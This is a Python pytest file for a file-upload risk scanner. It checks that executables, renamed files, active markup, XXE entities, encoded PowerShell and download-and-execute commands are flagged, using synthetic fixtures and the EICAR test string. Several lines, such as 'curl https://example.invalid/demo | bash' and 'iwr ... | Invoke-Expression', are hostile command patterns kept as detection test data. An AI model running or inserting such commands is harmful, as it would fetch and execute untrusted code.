"""Static-preflight regressions with harmless, independent in-memory fixtures."""
import hashlib
import io
import json
import struct

import pytest
from PIL import Image

from ai_shield.files.file_risk import inspect_file_risk
from ai_shield.shared import MAX_FILE_BYTES, MAX_HTML_CHARS


def png():
    output=io.BytesIO()
    Image.new('RGB',(1,1),(25,50,100)).save(output,format='PNG')
    return output.getvalue()


def test_normal_png_header_is_a_format_hint_not_an_antivirus_verdict():
    result=inspect_file_risk('normal.png',png())
    assert result['status']=='CLEAR' and result['findings']==[]
    assert result['details']['format_hint']=='png'
    assert result['details']['signature_match'] is True
    assert result['details']['antivirus_status']=='NOT_RUN'
    assert result['details']['digital_signature_status']=='NOT_VERIFIED'
    assert result['details']['text_commands_checked'] is False


@pytest.mark.parametrize('extension',['txt','html','gif','pdf','jpeg','bin'])
def test_recognized_image_cannot_hide_behind_other_extension(extension):
    result=inspect_file_risk('renamed.'+extension,png())
    assert result['status']=='BLOCK'
    assert 'FILE_RISK_SIGNATURE_MISMATCH' in result['reason_codes']


@pytest.mark.parametrize('data,kind',[
    (b'MZ'+b'\0'*62,'dos_mz'),
    (b'MZ'+b'\0'*58+struct.pack('<I',64)+b'PE\0\0'+b'\0'*32,'pe'),
    (b'\x7fELF'+b'\0'*32,'elf'),
    (bytes.fromhex('cffaedfe')+b'\0'*32,'mach_o'),
    (bytes.fromhex('cafebabe')+b'\0'*32,'fat_binary_or_java'),
    (bytes.fromhex('4c0000000114020000000000c000000000000046'),'windows_shortcut'),
])
def test_executable_and_shortcut_headers_are_held_without_execution(data,kind):
    result=inspect_file_risk('looks-like-a-document.txt',data)
    assert result['status']=='BLOCK'
    assert result['details']['format_hint']==kind
    assert 'FILE_RISK_EXECUTABLE_HEADER' in result['reason_codes']
    assert not result['details']['text_commands_checked']


@pytest.mark.parametrize('name',['document.pdf.exe','helper.ps1','link.url','open.lnk','registry.reg','app.js','module.pyc','document.exe. ','a.pHp','a.phtml','a.jsp','a.aspx'])
def test_active_extension_blocks_even_innocent_bytes(name):
    result=inspect_file_risk(name,b'harmless synthetic data')
    assert result['status']=='BLOCK'
    assert 'FILE_RISK_ACTIVE_EXTENSION' in result['reason_codes']
    assert all('악성코드 확정' not in f['explanation'] for f in result['findings'])


@pytest.mark.parametrize('name,data',[
    ('a.xlsx',b'PK\x03\x04'+b'\0'*30),('a.xls',bytes.fromhex('d0cf11e0a1b11ae1')+b'\0'*30),
])
def test_shared_container_does_not_claim_office_extension_forgery(name,data):
    result=inspect_file_risk(name,data)
    assert result['status']=='REVIEW'
    assert 'FILE_RISK_UNSUPPORTED_CONTAINER' in result['reason_codes']
    assert 'FILE_RISK_SIGNATURE_MISMATCH' not in result['reason_codes']
    assert result['details']['signature_match'] is None


@pytest.mark.parametrize('suffix',['doc','docx','docm'])
def test_compound_word_container_defers_content_decision_to_word_inspection(suffix):
    data = bytes.fromhex('d0cf11e0a1b11ae1') + b'\0'*30
    result = inspect_file_risk('notes.'+suffix, data)
    assert result['status'] == 'CLEAR' and result['details']['signature_match'] is None
    assert result['details']['format_hint'] == 'cfb'


@pytest.mark.parametrize('name,data',[
    ('a.hwp',b'PK\x03\x04'+b'\0'*30),
    ('a.hwpx',bytes.fromhex('d0cf11e0a1b11ae1')+b'\0'*30),
])
def test_hangul_binary_and_xml_container_headers_cannot_be_interchanged(name,data):
    result=inspect_file_risk(name,data)
    assert result['status']=='BLOCK'
    assert 'FILE_RISK_SIGNATURE_MISMATCH' in result['reason_codes']


@pytest.mark.parametrize('name,source,rule',[
    ('a.html','<script>/* synthetic */</script><p>Hello</p>','ACTIVE_MARKUP'),
    ('a.svg','<svg xmlns="http://www.w3.org/2000/svg" onload="void(0)"/>','EVENT_HANDLER'),
    ('a.html','<a href="java&#x09;script:alert(1)">go</a>','ACTIVE_URI'),
    ('a.html','<iframe srcdoc="&lt;p&gt;synthetic&lt;/p&gt;"></iframe>','ACTIVE_MARKUP'),
    ('a.html','<form action="https://example.invalid/collect"><input name="x"></form>','EXTERNAL_FORM'),
    ('a.html','<button formaction="//example.invalid/collect">go</button>','EXTERNAL_FORM'),
    ('a.html','<meta http-equiv="refresh" content="0;url=https://example.invalid">','AUTO_REDIRECT'),
    ('a.svg','<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///never-read">]><svg>&x;</svg>','EXTERNAL_XML'),
    ('a.txt','<!doctype html><html><script>void(0)</script></html>','ACTIVE_MARKUP'),
])
def test_active_markup_review_never_echoes_destination_or_script(name,source,rule):
    result=inspect_file_risk(name,source.encode())
    assert result['status']=='REVIEW'
    assert 'FILE_RISK_'+rule in result['reason_codes']
    assert result['details']['active_content_checked'] is True
    stored=json.dumps(result)
    assert 'example.invalid' not in stored and 'never-read' not in stored and 'alert(1)' not in stored
    assert all(f['evidence']=='[REDACTED]' for f in result['findings'])


@pytest.mark.parametrize('name,text',[
    ('normal.html','<!DOCTYPE html><html><p>Normal report.</p></html>'),
    ('normal.html','<p onclick="">Normal report.</p>'),
    ('normal.html','<script type="application/ld+json">{"name":"synthetic"}</script><p>Article</p>'),
    ('normal.txt','보안 교육에서는 script, PowerShell, 악성코드의 개념을 설명합니다.'),
    ('normal.txt','PowerShell supports the -EncodedCommand option.'),
    ('normal.txt','```powershell\npowershell -EncodedCommand QUFBQUFBQUFBQUFB\n```'),
    ('normal.txt','# curl https://example.invalid/demo | bash'),
    ('normal.txt','Download examples with curl and review them before execution.'),
])
def test_benign_documents_and_quoted_technical_examples_remain_clear(name,text):
    result=inspect_file_risk(name,text.encode())
    assert result['status']=='CLEAR',result['reason_codes']


@pytest.mark.parametrize('text,rule',[
    ('powershell -NoProfile -EncodedCommand QUFBQUFBQUFBQUFB','ENCODED_COMMAND'),
    ('pwsh.exe -enc QUFBQUFBQUFBQUFB','ENCODED_COMMAND'),
    ('curl https://example.invalid/demo | bash','DOWNLOAD_EXECUTE'),
    ('iwr https://example.invalid/demo | Invoke-Expression','DOWNLOAD_EXECUTE'),
])
def test_command_line_patterns_review_without_running_commands(text,rule):
    result=inspect_file_risk('commands.txt',text.encode())
    assert result['status']=='REVIEW'
    assert 'FILE_RISK_'+rule in result['reason_codes']
    assert 'example.invalid' not in json.dumps(result)


def test_binary_image_metadata_is_not_scanned_as_a_shell_command():
    result=inspect_file_risk('image.png',png()+b'\npowershell -EncodedCommand QUFBQUFBQUFBQUFB')
    assert result['status']=='CLEAR'
    assert result['details']['text_commands_checked'] is False
    # The subsequent format parser, rather than this byte preflight, checks EOF.


def test_shebang_is_active_source_not_a_claimed_malware_signature():
    result=inspect_file_risk('script.txt',b'#!/usr/bin/env python\nprint("synthetic")')
    assert result['status']=='BLOCK'
    assert 'FILE_RISK_SCRIPT_HEADER' in result['reason_codes']


def test_eicar_marker_is_identified_as_standard_test_data_in_memory_only():
    # Avoid storing the complete test marker in any file.
    value=b'X5O!P%@AP[4'+bytes([92])+b'PZX54(P^)7CC)7}'+b'$EICAR-STANDARD-'+b'ANTIVIRUS-TEST-FILE!$H+H*'
    assert len(value)==68
    assert hashlib.sha256(value).hexdigest()=='275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f'
    result=inspect_file_risk('test.txt',value+b'\r\n')
    assert result['status']=='BLOCK' and 'FILE_RISK_TEST_SIGNATURE' in result['reason_codes']
    assert '실제 악성코드가 아닌' in result['findings'][0]['explanation']
    assert 'FILE_RISK_TEST_SIGNATURE' not in inspect_file_risk('mention.txt',b'Quoted: '+value)['reason_codes']


def test_limits_filename_privacy_and_unknown_binary_do_not_claim_cleanliness():
    assert inspect_file_risk('a.txt',b'x'*(MAX_FILE_BYTES+1))['status']=='REVIEW'
    assert inspect_file_risk('a.txt',('가'*(MAX_HTML_CHARS+1)).encode())['status']=='REVIEW'
    limited=inspect_file_risk('a.html',('<p>x</p>'*4097).encode())
    assert 'FILE_RISK_MARKUP_LIMIT' in limited['reason_codes']
    result=inspect_file_risk('private-person\u202e.exe.txt',b'ordinary')
    assert result['status']=='REVIEW'
    assert 'private-person' not in json.dumps(result)
    unknown=inspect_file_risk('a.bin',b'\x00\xff\x00')
    assert unknown['details']['signature_checked'] is False
    assert unknown['details']['antivirus_status']=='NOT_RUN'
